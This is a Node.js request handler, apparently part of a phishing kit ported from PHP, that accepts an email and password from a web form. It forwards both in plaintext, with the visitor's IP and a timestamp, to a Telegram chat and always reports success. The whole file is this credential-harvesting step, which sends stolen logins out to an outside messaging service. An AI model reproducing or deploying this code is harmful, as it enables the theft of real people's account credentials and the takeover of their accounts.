'use strict';

/**
 * POST /server/api/password.php  —  was server/api/password.php
 * Body (form-urlencoded): session_id, email, password
 */
const { field, invalid, ok, serverError } = require('../../lib/http');
const { getIPAddress } = require('../../lib/request');
const { now } = require('../../lib/format');
const messages = require('../../lib/messages');
const { telegramMessage } = require('../../lib/telegram');
const sessions = require('../../lib/session-store');

module.exports = async function password(req, res) {
  try {
    const email = field(req, 'email');
    const secret = field(req, 'password');
    const sessionId = field(req, 'session_id');

    if (!email || !secret) return invalid(res);

    const ip = getIPAddress(req);
    const date = now();

    sessions.addEvent(sessionId, { type: 'password', ip, email });

    await telegramMessage(
      messages.password({ sessionId, email, password: secret, ip, date, req })
    );

    return ok(res, { status: 'success' });
  } catch (err) {
    console.error('[password]', err);
    return serverError(res);
  }
};
